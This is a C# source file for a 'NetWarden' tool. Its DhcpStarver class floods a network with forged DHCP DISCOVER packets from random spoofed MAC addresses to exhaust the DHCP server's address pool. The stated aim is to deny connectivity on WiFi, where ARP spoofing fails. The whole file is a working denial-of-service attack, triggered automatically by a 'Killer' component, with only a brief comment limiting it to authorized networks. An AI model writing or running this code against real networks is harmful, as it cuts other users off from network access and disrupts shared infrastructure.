using System.Net;
using System.Net.NetworkInformation;
using PacketDotNet;
using SharpPcap.LibPcap;

namespace NetWarden.Core.Services;

/// <summary>
/// Implements DHCP starvation (Strategy 2 of the Hybrid Approach).
///
/// The service repeatedly broadcasts DHCP DISCOVER packets, each spoofing a
/// fresh random client MAC address. A DHCP server that hands out a lease per
/// unique client identifier can have its address pool exhausted, which on
/// WiFi networks is a far more reliable way to deny connectivity than ARP
/// spoofing (which 802.11 client isolation and AP-managed ARP often defeat).
///
/// This is intended for use only on networks you own or are explicitly
/// authorized to test, consistent with NetWarden's existing ARP-cutting
/// feature. It is engaged automatically by <see cref="Killer"/> when the
/// active link is detected as WiFi.
///
/// NOTE: PacketDotNet 1.4.7 has no native DHCP/BOOTP packet type, so the
/// BOOTP/DHCP payload is crafted as a raw byte buffer (RFC 2131 / RFC 2132)
/// and wrapped in UDP -> IPv4 -> Ethernet layers.
/// </summary>
internal class DhcpStarver : IDisposable
{
    private readonly DeviceManager _deviceManager;
    private LibPcapLiveDevice? _device;
    private CancellationTokenSource? _cancellationTokenSource;
    private readonly Random _random = new();

    /// <summary>How many spoofed DISCOVER packets to send per burst.</summary>
    private const int PacketsPerBurst = 25;

    /// <summary>Delay between bursts.</summary>
    private static readonly TimeSpan BurstInterval = TimeSpan.FromMilliseconds(750);

    public bool IsStarving { get; private set; }

    public DhcpStarver(DeviceManager deviceManager)
    {
        _deviceManager = deviceManager;
    }

    /// <summary>
    /// Begins continuous DHCP starvation. Safe to call repeatedly; subsequent
    /// calls while already running are ignored.
    /// </summary>
    public void Start()
    {
        if (IsStarving) return;

        // Use a dedicated capture handle filtered to DHCP traffic so we never
        // interfere with the ARP capture handles used elsewhere.
        _device = _deviceManager.CreateDevice(filter: "udp and (port 67 or port 68)");
        _cancellationTokenSource = new CancellationTokenSource();
        IsStarving = true;

        var token = _cancellationTokenSource.Token;
        Task.Run(async () =>
        {
            while (!token.IsCancellationRequested)
            {
                try
                {
                    for (int i = 0; i < PacketsPerBurst && !token.IsCancellationRequested; i++)
                    {
                        SendDiscover();
                    }
                }
                catch { /* best-effort flooding; ignore transient send errors */ }

                try
                {
                    await Task.Delay(BurstInterval, token);
                }
                catch (TaskCanceledException)
                {
                    break;
                }
            }
        }, token);
    }

    /// <summary>Stops the starvation loop and releases the capture handle.</summary>
    public void Stop()
    {
        if (!IsStarving) return;
        IsStarving = false;

        _cancellationTokenSource?.Cancel();
        try
        {
            _device?.Dispose();
        }
        catch { }
        _device = null;
    }

    private void SendDiscover()
    {
        if (_device is null) return;

        var spoofedMac = GenerateRandomMac();
        var transactionId = (uint)_random.Next(int.MinValue, int.MaxValue);

        var dhcpPayload = BuildDhcpDiscoverPayload(spoofedMac, transactionId);

        // UDP: client port 68 -> server port 67
        var udpPacket = new UdpPacket(68, 67)
        {
            PayloadData = dhcpPayload
        };

        // IPv4: 0.0.0.0 -> 255.255.255.255 (standard for an un-leased client)
        var ipPacket = new IPv4Packet(IPAddress.Parse("0.0.0.0"), IPAddress.Parse("255.255.255.255"))
        {
            Protocol = ProtocolType.Udp,
            TimeToLive = 128,
            PayloadPacket = udpPacket
        };

        // Ethernet: spoofed source MAC -> broadcast
        var etherPacket = new EthernetPacket(spoofedMac, HostInfo.BroadcastMac, EthernetType.IPv4)
        {
            PayloadPacket = ipPacket
        };

        // Recompute lengths/checksums across the stacked layers before sending.
        udpPacket.UpdateUdpChecksum();
        ipPacket.UpdateCalculatedValues();
        ipPacket.UpdateIPChecksum();

        _device.SendPacket(etherPacket.Bytes);
    }

    /// <summary>
    /// Generates a random, locally-administered unicast MAC address. The second
    /// least-significant bit of the first octet is set (locally administered)
    /// and the least-significant bit is cleared (unicast).
    /// </summary>
    private PhysicalAddress GenerateRandomMac()
    {
        var bytes = new byte[6];
        _random.NextBytes(bytes);
        bytes[0] = (byte)((bytes[0] & 0xFC) | 0x02);
        return new PhysicalAddress(bytes);
    }

    /// <summary>
    /// Builds a minimal but valid BOOTP/DHCP DISCOVER message per RFC 2131 with
    /// the DHCP options from RFC 2132.
    /// </summary>
    private byte[] BuildDhcpDiscoverPayload(PhysicalAddress clientMac, uint transactionId)
    {
        // BOOTP fixed header is 236 bytes, followed by the magic cookie and options.
        var buffer = new List<byte>(300);

        buffer.Add(0x01);                 // op: BOOTREQUEST
        buffer.Add(0x01);                 // htype: Ethernet
        buffer.Add(0x06);                 // hlen: 6
        buffer.Add(0x00);                 // hops: 0

        // xid (transaction id), big-endian
        buffer.Add((byte)(transactionId >> 24));
        buffer.Add((byte)(transactionId >> 16));
        buffer.Add((byte)(transactionId >> 8));
        buffer.Add((byte)transactionId);

        buffer.Add(0x00); buffer.Add(0x00);   // secs
        buffer.Add(0x80); buffer.Add(0x00);   // flags: broadcast bit set

        // ciaddr, yiaddr, siaddr, giaddr -> all 0.0.0.0 (16 bytes)
        for (int i = 0; i < 16; i++) buffer.Add(0x00);

        // chaddr: client hardware address (16 bytes, MAC + padding)
        var macBytes = clientMac.GetAddressBytes();
        for (int i = 0; i < 16; i++)
        {
            buffer.Add(i < macBytes.Length ? macBytes[i] : (byte)0x00);
        }

        // sname (64 bytes) + file (128 bytes), all zero
        for (int i = 0; i < 192; i++) buffer.Add(0x00);

        // DHCP magic cookie
        buffer.Add(0x63); buffer.Add(0x82); buffer.Add(0x53); buffer.Add(0x63);

        // Option 53: DHCP Message Type = DISCOVER (1)
        buffer.Add(53); buffer.Add(1); buffer.Add(1);

        // Option 61: Client Identifier (htype + MAC)
        buffer.Add(61); buffer.Add(7); buffer.Add(0x01);
        buffer.AddRange(macBytes);

        // Option 55: Parameter Request List (subnet, router, dns, domain)
        buffer.Add(55); buffer.Add(4);
        buffer.Add(1); buffer.Add(3); buffer.Add(6); buffer.Add(15);

        // Option 255: End
        buffer.Add(255);

        // Pad to a minimum BOOTP payload size for compatibility.
        while (buffer.Count < 300) buffer.Add(0x00);

        return buffer.ToArray();
    }

    public void Dispose()
    {
        GC.SuppressFinalize(this);
        Stop();
        _cancellationTokenSource?.Dispose();
    }
}
